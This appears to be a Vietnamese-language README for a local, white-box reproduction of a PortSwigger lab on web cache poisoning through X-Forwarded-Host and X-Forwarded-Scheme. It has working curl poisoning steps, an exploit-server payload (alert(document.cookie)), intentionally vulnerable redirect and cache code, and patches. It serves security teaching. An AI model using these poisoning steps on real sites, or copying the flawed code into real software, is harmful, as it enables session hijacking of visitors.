# Lab: Web cache poisoning with multiple headers (Bản tiếng Việt)

> **PortSwigger Web Security Academy — PRACTITIONER** · tái hiện white-box (Python/aiohttp + Docker)
>
> **Định dạng lab ID gốc:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Mục tiêu:** đầu độc bộ nhớ đệm bằng một phản hồi thực thi `alert(document.cookie)` trong trình duyệt của nạn nhân. Người dùng truy cập trang chủ khoảng một lần mỗi phút.
> **Gợi ý:** lab hỗ trợ cả hai header `X-Forwarded-Host` và `X-Forwarded-Scheme`.

Một bản tái hiện thực hành kiểu white-box (hộp trắng): thay vì thao tác mù quáng (black-box), bạn đọc chính xác mã nguồn khiến cache vừa có thể lưu được vừa dễ bị đầu độc, truy vết luồng yêu cầu xuyên qua tầng cache trong tiến trình (in-process cache), và tái tạo nguyên văn lời giải chính thức trên chính các container của bạn.

---

## 1. TL;DR — chạy lab

```bash
docker compose up --build
```

Lab dùng DNS wildcard công khai **`lvh.me`** (→ `127.0.0.1`), nên không cần chỉnh sửa file `hosts`:

| Dịch vụ | URL | Chạy gì |
|---|---|---|
| `lab` | http://academy.lvh.me:3200 | Máy chủ **Có lỗ hổng** (`server.py`) — tấn công cái này |
| `lab-secure` | http://academy.lvh.me:3201 | Máy chủ **Đã vá** (`secure_server.py`) — để so sánh |
| `exploit-server` (trình soạn thảo) | http://localhost:8892 | Hạ tầng của kẻ tấn công — sửa & lưu payload |
| `exploit-server` (payload) | https://localhost:9444/resources/js/tracking.js | Đích của script bị đầu độc (certificate tự ký — chấp nhận cảnh báo hoặc dùng `--ignore-certificate-errors`) |

Không có Docker? `pip install -r requirements.txt`, rồi chạy `python server.py` (Python ≥ 3.11).

```bash
# Rebuild after editing code
docker compose up --build -d
# Flush the app's cache (re-do the lab cleanly)
curl -s 'http://127.0.0.1:3200/reset' -H 'Host: academy.lvh.me:3200' >/dev/null
```

---

## 2. Thử thách

Trang chủ của cửa hàng nạp một script theo dõi (tracking script):

```html
<script type="text/javascript" src="/resources/js/tracking.js"></script>
```

Ứng dụng được đặt phía sau một **cache (bộ nhớ đệm)** — nơi lưu các phản hồi GET với khóa (key) *chỉ dựa trên URL của yêu cầu* (path + query). Phía sau cache, ứng dụng dựng một **chuyển hướng HTTPS (redirect)** từ hai header mà kẻ tấn công kiểm soát được:

```
X-Forwarded-Scheme: nothttps        → "the reverse proxy terminated TLS, force me to https"
X-Forwarded-Host:   <attacker host> → the redirect's hostname
```

Chỉ một yêu cầu duy nhất mang hai header đó là đủ để đầu độc (poison) mục cache của URL ấy: từ đó về sau, **bất kỳ** yêu cầu nào tới cùng URL — kể cả một yêu cầu hoàn toàn sạch, không hề có header — đều nhận được chuyển hướng 302 của kẻ tấn công. Khi trình duyệt của nạn nhân yêu cầu `/resources/js/tracking.js`, cache phục vụ chuyển hướng đã bị đầu độc, trình duyệt đi theo nó tới exploit server, và script của kẻ tấn công chạy ngay trong origin của lab → `alert(document.cookie)`.

Bắt đầu từ đây:

```
http://academy.lvh.me:3200/
```

---

## 3. Lời giải từng bước (bám sát lời giải chính thức, trên các host cục bộ)

### Bước 1 — tìm tài nguyên có thể lưu vào cache

Nạp trang chủ và quan sát yêu cầu tới `/resources/js/tracking.js`.
Trong Burp (hoặc DevTools), nhìn vào các header của phản hồi:

```
X-Cache: miss
```

URL này có thể lưu vào cache (cacheable). (Gửi lại chính URL đó sau đó sẽ thấy `X-Cache: hit`.)

![Bước 1 - trang chủ đang nạp tracking.js](evidence/step-1-home.png)

### Bước 2 — xác nhận X-Forwarded-Scheme kích hoạt chuyển hướng

Gửi yêu cầu kèm một tham số query cache-buster (tham số chống trùng cache) và
header `X-Forwarded-Scheme: nothttps`:

```
GET /resources/js/tracking.js?cb=1
X-Forwarded-Scheme: nothttps
```

→ **302**, `Location: https://academy.lvh.me:3200/resources/js/tracking.js?cb=1`
(mọi giá trị khác `https` đều bị coi là "proxy đã kết thúc TLS").

### Bước 3 — kết hợp với X-Forwarded-Host để kiểm soát đích chuyển hướng

Thêm header thứ hai:

```
GET /resources/js/tracking.js?cb=1
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: example.com
```

→ **302**, `Location: https://example.com/resources/js/tracking.js?cb=1`

Kẻ tấn công kiểm soát host (tên máy chủ) của chuyển hướng. **Đây chính là sink (điểm tới của dữ liệu độc hại).**

### Bước 4 — đầu độc URL sạch (bỏ cache-buster)

Trình duyệt của nạn nhân yêu cầu URL **không có** chuỗi query, nên mục được lưu phải có khóa là URL sạch. Gửi lại chính xác yêu cầu đó:

```
GET /resources/js/tracking.js
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: localhost:9444      ← our exploit server
```

→ 302, `Location: https://localhost:9444/resources/js/tracking.js`, `X-Cache: miss`
(phản hồi giờ đã được lưu).

### Bước 5 — xác minh việc đầu độc (yêu cầu sạch, không có header)

Gửi cùng URL đó với **không** hề có header `X-Forwarded-*` nào:

```
GET /resources/js/tracking.js
```

→ **302**, `Location: https://localhost:9444/resources/js/tracking.js`, **`X-Cache: hit`**

Cache phục vụ mục đã bị đầu độc cho một yêu cầu hoàn toàn sạch. Toàn bộ cuộc tấn công nằm gọn trong một dòng: cache key (khóa cache) chưa bao giờ bao gồm những header mà phản hồi phụ thuộc vào.

Bản ghi thô ([evidence/raw-poison-transcript.txt](evidence/raw-poison-transcript.txt)):

```text
--- POISON REQUEST (clean URL, attacker headers) ---
GET /resources/js/tracking.js   Host: academy.lvh.me:3200
X-Forwarded-Scheme: nothttps
X-Forwarded-Host: localhost:9444
=> HTTP 302  Location: https://localhost:9444/resources/js/tracking.js  X-Cache: miss

--- VICTIM REQUEST (clean, NO headers; same URL) ---
GET /resources/js/tracking.js   Host: academy.lvh.me:3200
=> HTTP 302  Location: https://localhost:9444/resources/js/tracking.js  X-Cache: hit

--- EXPLOIT SERVER (https://localhost:9444/resources/js/tracking.js) ---
=> HTTP 200  body: alert(document.cookie)
```

### Bước 6 — dàn dựng payload trên exploit server

Mở trình soạn thảo tại **http://localhost:8892** — nội dung được lưu cho
`/resources/js/tracking.js` mặc định đúng bằng mục tiêu của lab:

```
alert(document.cookie)
```

![Bước 2 - trình soạn thảo exploit server](evidence/step-2-exploit-editor.png)

Xác minh nó được phục vụ qua HTTPS (đúng scheme mà chuyển hướng dùng):

```
GET https://localhost:9444/resources/js/tracking.js
→ 200, body: alert(document.cookie)
```

![Bước 3 - payload khai thác được phục vụ qua HTTPS](evidence/step-3-exploit-payload.png)

### Bước 7 — tung ra (deliver)

Nạp lại trang chủ (hoặc trực tiếp `/resources/js/tracking.js`) trong một trình duyệt mà yêu cầu của nó được phục vụ bởi cache đã bị đầu độc: trình duyệt đi theo 302 tới `https://localhost:9444/resources/js/tracking.js` và thực thi `alert(document.cookie)` **ngay trong origin của lab** — giá trị cookie đó chính là của nạn nhân. Hãy tiếp tục đầu độc lại (mục cache hết hạn sau `CACHE_TTL` giây, mặc định 60) cho đến khi lượt truy cập của nạn nhân rơi đúng vào cửa sổ đã bị đầu độc.

---

## 4. White-box: mã nguồn dễ bị tấn công thực sự trông như thế nào

Mọi thứ dưới đây đều nằm trong [`lab_common.py`](lab_common.py) — hãy nghiên cứu các chú thích ngay trong mã nguồn. Ba thành phần then chốt:

**① Sink — chuyển hướng được dựng từ các header của kẻ tấn công** (`build_redirect`):

```python
xfs = request.headers.get("X-Forwarded-Scheme", "").lower()
if xfs and xfs != "https":
    host = request.headers.get("X-Forwarded-Host", "") or request.host
    qs = request.query_string
    url = f"https://{host}{request.path}" + (("?" + qs) if qs else "")
    return web.HTTPFound(url)          # ← fully attacker-controlled Location
```

**② Cache chỉ khóa (key) trên URL** (`cache_key` / `cache_middleware`):

```python
key = request.path + (("?" + qs) if qs else "")
# ... header variants are NOT part of the key ...  ← the flaw
```

**③ Cache lưu các phản hồi 302 và phát lại chúng** (`cache_store`):

```python
if request.method != "GET": return resp
if resp.status not in (200, 302): return resp
CACHE[cache_key(request)] = { "status": resp.status, "headers": ... }
```

**Luồng dữ liệu của cuộc tấn công:**

```
attacker
   │  GET /resources/js/tracking.js
   │  X-Forwarded-Scheme: nothttps
   │  X-Forwarded-Host:  localhost:9444
   ▼
cache middleware → miss → handler
   ├─ build_redirect(): 302 Location: https://localhost:9444/resources/js/tracking.js
   └─ cache_store(): key = "/resources/js/tracking.js" (NO query, NO headers)
   │
   ▼  (victim later)
GET /resources/js/tracking.js   (clean, no headers)
   ▼
cache middleware → HIT → replay: 302 → https://localhost:9444/…
   ▼
victim browser fetches exploit script → alert(document.cookie) runs
```

Vì sao cache là kẻ "tiếp tay": phản hồi dễ bị tấn công phụ thuộc vào `X-Forwarded-Scheme` + `X-Forwarded-Host`, nhưng cache key bỏ qua chúng — đúng mô thức **unkeyed input (đầu vào không nằm trong cache key)** kinh điển của cache poisoning. Bản thân phản hồi 302 có thể lưu vào cache (không có `Set-Cookie`, là GET, status 302), nên chất độc mới "bám" được.

Việc khai thác đòi hỏi ba điều kiện:

```text
Response depends on a request header that is NOT part of the cache key
        +
The response is cacheable (GET, no Set-Cookie, 2xx/3xx)
        +
The cached variant is reachable by a clean request to the same URL
        =
One malicious request poisons the URL for every subsequent visitor
```

---

## 5. Các khái niệm cache poisoning bạn có thể quan sát trong lab này

1. **Unkeyed input (đầu vào không nằm trong khóa) so với keyed input (đầu vào nằm trong khóa).** Mọi thứ làm thay đổi phản hồi đều phải nằm trong cache key. Ở đây khóa chỉ là `path + query`; hai header `X-Forwarded-*` không nằm trong khóa, nên kẻ tấn công có thể chèn nội dung phản hồi (chuyển hướng) cho những người dùng khác.
2. **Cache key và cache-buster (tham số chống trùng cache).** *Cache-buster* là một tham số query duy nhất giúp các bài kiểm thử của bạn nằm ngoài cache dùng chung. Cú đầu độc cuối cùng phải nhắm vào URL **sạch** (không có query), vì đó chính là URL mà trình duyệt của nạn nhân yêu cầu.
3. **Ranh giới tin cậy của header (header trust boundaries).** `X-Forwarded-Host` / `X-Forwarded-Scheme` chỉ an toàn khi được đặt bởi một reverse proxy (proxy ngược) đáng tin cậy. Một origin mù quáng tôn trọng chúng từ bất kỳ client nào chính là trao hostname của chuyển hướng cho kẻ tấn công.
4. **Phản hồi 302 có thể lưu vào cache.** "Redirect (chuyển hướng)" ≠ "đừng lưu cache". Bất kỳ URL nào có thể cache, nằm trong khóa, trả về một chuyển hướng chịu ảnh hưởng của kẻ tấn công đều có thể dùng để đưa khách truy cập tới một host bên ngoài — thường kéo theo cả cookie của họ trên yêu cầu tiếp theo tới domain của kẻ tấn công (một nguyên thủy *cướp phiên / session hijacking*).
5. **`Vary` là cách để cache khóa theo header.** Thêm `Vary: X-Forwarded-Host, X-Forwarded-Scheme` khiến cache lưu các biến thể riêng biệt theo từng giá trị header — đây là bản vá tối thiểu chính thức cho unkeyed input.

---

## 6. Kiểm chứng không cần trình duyệt

```bash
# 1) Asset is cacheable (initial miss)
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js' -H 'Host: academy.lvh.me:3200' | grep -iE 'HTTP|X-Cache'

# 2) X-Forwarded-Scheme alone → 302 to same URL over https
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js?cb=1' -H 'Host: academy.lvh.me:3200' -H 'X-Forwarded-Scheme: nothttps' | grep -iE 'HTTP|location'

# 3) + X-Forwarded-Host → Location is attacker-controlled
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js?cb=1' -H 'Host: academy.lvh.me:3200' -H 'X-Forwarded-Scheme: nothttps' -H 'X-Forwarded-Host: example.com' | grep -iE 'HTTP|location'

# 4) poison the CLEAN URL → then a clean request gets the poisoned cache hit
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js' -H 'Host: academy.lvh.me:3200' -H 'X-Forwarded-Scheme: nothttps' -H 'X-Forwarded-Host: localhost:9444' | grep -iE 'HTTP|location|X-Cache'
curl -si 'http://127.0.0.1:3200/resources/js/tracking.js' -H 'Host: academy.lvh.me:3200' | grep -iE 'HTTP|location|X-Cache'
# → HTTP 302, Location: https://localhost:9444/…, X-Cache: hit   ← poisoned

# 5) exploit server serves the script over https
curl -sk 'https://localhost:9444/resources/js/tracking.js'      # → alert(document.cookie)
```

---

## 7. Các bản vá ([`secure_server.py`](secure_server.py))

Bản build an toàn áp dụng hai bản vá, ánh xạ lên phần mã dễ bị tấn công:

```python
# FIX #1 — the cache varies on the headers that change the response
resp.headers["Vary"] = "X-Forwarded-Host, X-Forwarded-Scheme"
```

```python
# FIX #2 — don't build redirects from unvalidated headers
def build_redirect(request):
    if app_secure():
        return None          # no trusted proxy configured → ignore both headers
```

Có thể quan sát thấy (chạy cùng các yêu cầu đó nhắm vào cổng **3201**):

| Đầu vào tấn công | Có lỗ hổng (3200) | Đã vá (3201) |
|---|---|---|
| `X-Forwarded-Scheme: nothttps` trên tracking.js | **302** chuyển hướng https | 200 (các header bị bỏ qua) |
| `+ X-Forwarded-Host: localhost:9444` | 302 → host của kẻ tấn công | 200 (các header bị bỏ qua) |
| yêu cầu sạch sau khi đầu độc | **302 tới exploit server** (`X-Cache: hit`) | 200 script thật (`X-Cache: hit`, có `Vary`) |

Phòng thủ theo chiều sâu (defence in depth) đạt chuẩn production cho lớp lỗi này còn đi xa hơn:

- **Chỉ tin tưởng `X-Forwarded-*` từ các reverse proxy đã biết** (kiểm tra peer trực tiếp, ví dụ các IP loopback/proxy) — không bao giờ từ bất kỳ client nào.
- **Giữ các dữ liệu vào do người dùng kiểm soát nằm ngoài URL chuyển hướng**; hãy dựng đích từ cấu hình đã được kiểm chứng, hoặc dùng Location tương đối và để proxy tự thêm scheme/host.
- **Coi mọi header ảnh hưởng tới phản hồi là keyed (nằm trong khóa)**: đặt `Vary` trên `X-Forwarded-Host`, `X-Forwarded-Scheme`, `Host`, v.v., hoặc chuẩn hóa (normalise) và loại bỏ chúng trước khi đưa ra quyết định cache.
- **Không lưu các phản hồi 3xx vào cache theo mặc định** trừ khi chuyển hướng hoàn toàn nội bộ và nằm trong khóa.

---

## 8. Danh sách kiểm tra kiến thức

- [ ] Giải thích vì sao cache key (chỉ URL) là nguyên nhân gốc của lớp đầu độc này.
- [ ] Giải thích `X-Forwarded-Scheme` và `X-Forwarded-Host` làm gì và vì sao chúng chỉ được chấp nhận khi đến từ proxy.
- [ ] Giải thích vì sao 302 có thể lưu vào cache và vì sao chất độc tồn tại được ~60 giây.
- [ ] Giải thích vì sao cú đầu độc cuối cùng phải dùng URL sạch (không có cache-buster).
- [ ] Trình diễn một cache hit (trúng cache) bị đầu độc bằng một yêu cầu sạch (không header).
- [ ] Xác minh cùng cuộc tấn công thất bại trước bản build đã vá (3201) và giải thích vì sao.
- [ ] Giải thích cách `Vary` khắc phục unkeyed input trong cache.

---

*Bản tái hiện white-box cho [bộ sưu tập write-up PortSwigger Labs](../../../README.md). Nguồn: PortSwigger Web Security Academy — [Web cache poisoning with multiple headers](https://portswigger.net/web-security/web-cache-poisoning/exploiting-labs/lab-web-cache-poisoning-with-multiple-headers).*